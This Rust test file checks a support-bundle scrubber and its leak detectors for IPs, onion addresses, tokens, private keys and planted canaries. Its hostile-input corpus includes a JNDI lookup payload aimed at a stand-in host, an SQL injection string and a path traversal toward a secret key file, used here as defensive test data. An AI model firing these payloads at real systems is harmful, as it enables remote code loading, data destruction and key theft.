// SPDX-License-Identifier: AGPL-3.0-or-later
//! Scrubber properties and a hostile corpus (32 §8, IMP-RM5-017).

#![allow(
    clippy::unwrap_used,
    clippy::arithmetic_side_effects,
    clippy::indexing_slicing
)]

mod common;

use std::net::{Ipv4Addr, Ipv6Addr};

use candor_log::codes::ConfigClass;
use candor_support::scan::scan_patterns;
use candor_support::{BundleBuilder, Canaries, ConfigKey, HitKind, Options, open_bundle};
use common::{NOW, canaries, keypair};
use proptest::prelude::*;
use serde_json::Value;

/// Text that cannot extend an address into a different token.
const PAD: &str = "[ \t\n\"'()\\[\\]{},;<>|=/-]{0,6}";

fn every_string_is_closed_vocabulary(v: &Value) -> bool {
    let hex = |s: &str| s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'));
    match v {
        Value::String(s) => {
            s == "candor-support-bundle/1"
                || s == "server"
                || (s.len() == 64 && hex(s))
                || s.strip_prefix("ip-")
                    .is_some_and(|h| h.len() == 16 && hex(h))
                || s.strip_prefix("onion-")
                    .is_some_and(|h| h.len() == 16 && hex(h))
                || (s.len() == 17 && s.ends_with(":00Z"))
                || ConfigKey::ALL
                    .iter()
                    .any(|k| k.name() == s || k.clear_values().contains(&s.as_str()))
                || ["SAFE", "ADVANCED", "DANGEROUS"].contains(&s.as_str())
        }
        Value::Array(a) => a.iter().all(every_string_is_closed_vocabulary),
        Value::Object(o) => o.values().all(every_string_is_closed_vocabulary),
        _ => true,
    }
}

fn render(values: &[(ConfigKey, &str)]) -> String {
    let mut b = BundleBuilder::new(NOW, Options::default()).unwrap();
    for (k, v) in values {
        b.config(*k, ConfigClass::Safe, v).unwrap();
    }
    b.finish(&canaries()).unwrap().preview().to_owned()
}

fn any_key() -> impl Strategy<Value = ConfigKey> {
    proptest::sample::select(ConfigKey::ALL)
}

const HOSTILE: &[&str] = &[
    "",
    " ",
    "on\0",
    "off\n",
    "\u{202e}txt.exe",
    "ＴＲＵＥ",
    "\"}],\"leak\":\"x",
    "\\u0040",
    "${jndi:ldap://evil.example/a}",
    "'; DROP TABLE cases; --",
    "../../etc/candor/onion/hs_ed25519_secret_key",
    "reporter@example.org",
    "203.0.113.7",
    "2001:db8::7",
    "::ffff:203.0.113.7",
    "fe80::1%eth0",
    "AA:BB:CC:DD:EE:FF",
    "abcdefghij234567.ONION",
    "http://abcdefghij234567.onion/upload?token=abc",
    "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig",
    "Set-Cookie: session=deadbeef",
    // Assembled so that the repository secret scan does not see a key block.
    concat!("-----BEGIN ", "PRIVATE KEY-----"),
    "AGE-SECRET-KEY-1QQQQ",
    "550e8400-e29b-41d4-a716-446655440000",
    "correct horse battery staple atlas mango river piano cloud ember",
    "CANARY-7f3a-planted-at-install",
];

#[test]
fn hostile_corpus_never_reaches_the_bundle() {
    for (i, v) in HOSTILE.iter().enumerate() {
        let key = ConfigKey::ALL[i % ConfigKey::ALL.len()];
        let text = render(&[(key, v)]);
        let doc: Value = serde_json::from_str(&text).unwrap();
        assert!(every_string_is_closed_vocabulary(&doc), "{v:?}: {text}");
        if v.trim().len() >= 6 {
            assert!(!text.contains(v), "{v:?}");
        }
        // And as raw text, the detectors must cope.
        let _ = canaries().scan(v);
    }
}

#[test]
fn detectors_catch_each_kind() {
    for (text, kind) in [
        ("see abcdefghij234567.onion now", HitKind::Onion),
        (
            "x expyuzz4wqqyqhjnabcdefgh234567abcdefgh234567abcdefgh234d y",
            HitKind::Onion,
        ),
        ("peer=203.0.113.7:443", HitKind::Ipv4),
        ("v1.203.0.113.7", HitKind::Ipv4),
        ("addr:fe80::1", HitKind::Ipv6),
        ("[2001:db8:0:0:0:0:0:7]", HitKind::Ipv6),
        ("mac aa:bb:cc:dd:ee:ff", HitKind::Ipv6),
        ("a.b@example", HitKind::Email),
        ("x eyJhbGciOiJIUzI1NiJ9.eyJ9.s", HitKind::Jwt),
        ("Authorization: Bearer abc", HitKind::Credential),
        ("-----BEGIN OPENSSH PRIVATE KEY", HitKind::PrivateKey),
        ("id 550e8400-e29b-41d4-a716-446655440000.", HitKind::Uuid),
        (
            "k Zm9vYmFyMTIzNDU2Nzg5MGFiY2RlZkdISUpLTE1O",
            HitKind::HighEntropy,
        ),
    ] {
        assert_eq!(scan_patterns(text), Err(kind), "{text}");
    }
    for ok in [
        "tor.onion_published",
        "tor.onion_reachable",
        "\"2026-10-01T12:00Z\"",
        "version 1.2.3",
        "intake.passphrase_multi_report",
        "onion-0123456789abcdef ip-0123456789abcdef",
    ] {
        assert_eq!(scan_patterns(ok), Ok(()), "{ok}");
    }
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(512))]

    #[test]
    fn scan_never_panics(s in "\\PC{0,400}", bytes in proptest::collection::vec(any::<u8>(), 0..400)) {
        let _ = canaries().scan(&s);
        let _ = canaries().scan(&String::from_utf8_lossy(&bytes));
    }

    #[test]
    fn ipv4_is_found(pre in PAD, o in any::<[u8; 4]>(), post in PAD) {
        let text = format!("{pre}{}{post}", Ipv4Addr::from(o));
        prop_assert!(scan_patterns(&text).is_err(), "{}", text);
    }

    #[test]
    fn ipv6_is_found(pre in PAD, s in any::<[u16; 8]>(), zeros in any::<u8>(), post in PAD) {
        let mut segments = s;
        for (i, seg) in segments.iter_mut().enumerate() {
            if zeros & (1 << i) != 0 {
                *seg = 0;
            }
        }
        prop_assume!(segments != [0; 8]);
        let addr = Ipv6Addr::from(segments);
        let text = format!("{pre}{addr}{post}");
        prop_assert!(scan_patterns(&text).is_err(), "{}", text);
    }

    #[test]
    fn onion_is_found(pre in PAD, label in "[a-z2-7]{16,56}", post in PAD) {
        let text = format!("{pre}{label}.onion{post}");
        prop_assert!(scan_patterns(&text).is_err(), "{}", text);
    }

    #[test]
    fn email_and_uuid_are_found(
        pre in PAD,
        user in "[a-z0-9._]{1,12}",
        id in "[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
        post in PAD,
    ) {
        let email = format!("{pre}{user}@corp.example{post}");
        prop_assert!(scan_patterns(&email).is_err());
        let uuid = format!("{pre}{id}{post}");
        prop_assert!(scan_patterns(&uuid).is_err(), "{}", uuid);
    }

    #[test]
    fn planted_canary_is_found_anywhere_any_case(
        pre in "\\PC{0,60}",
        canary in "[A-Za-z0-9 _-]{8,40}",
        post in "\\PC{0,60}",
        upper in any::<bool>(),
    ) {
        let c = Canaries::new([canary.as_bytes()]).unwrap();
        let shown = if upper { canary.to_ascii_uppercase() } else { canary.to_ascii_lowercase() };
        prop_assert_eq!(c.scan(&format!("{pre}{shown}{post}")), Err(HitKind::Canary));
        let hex: String = canary.bytes().map(|b| format!("{b:02x}")).collect();
        prop_assert_eq!(c.scan(&format!("{pre}{hex}{post}")), Err(HitKind::Canary));
    }

    #[test]
    fn config_text_never_reaches_the_bundle(key in any_key(), tail in "\\PC{0,80}") {
        let value = format!("zzSeed{tail}");
        let text = render(&[(key, &value)]);
        prop_assert!(!text.to_lowercase().contains("zzseed"));
        let doc: Value = serde_json::from_str(&text).unwrap();
        prop_assert!(every_string_is_closed_vocabulary(&doc), "{}", text);
    }

    #[test]
    fn open_rejects_arbitrary_bytes(mut bytes in proptest::collection::vec(any::<u8>(), 0..2000), magic in any::<bool>()) {
        if magic {
            let mut m = b"CNDRSB01".to_vec();
            m.append(&mut bytes);
            bytes = m;
        }
        thread_local!(static KEY: candor_core::kem::KemKeyPair = keypair());
        prop_assert!(KEY.with(|k| open_bundle(&bytes, &k.private).is_err()));
    }
}
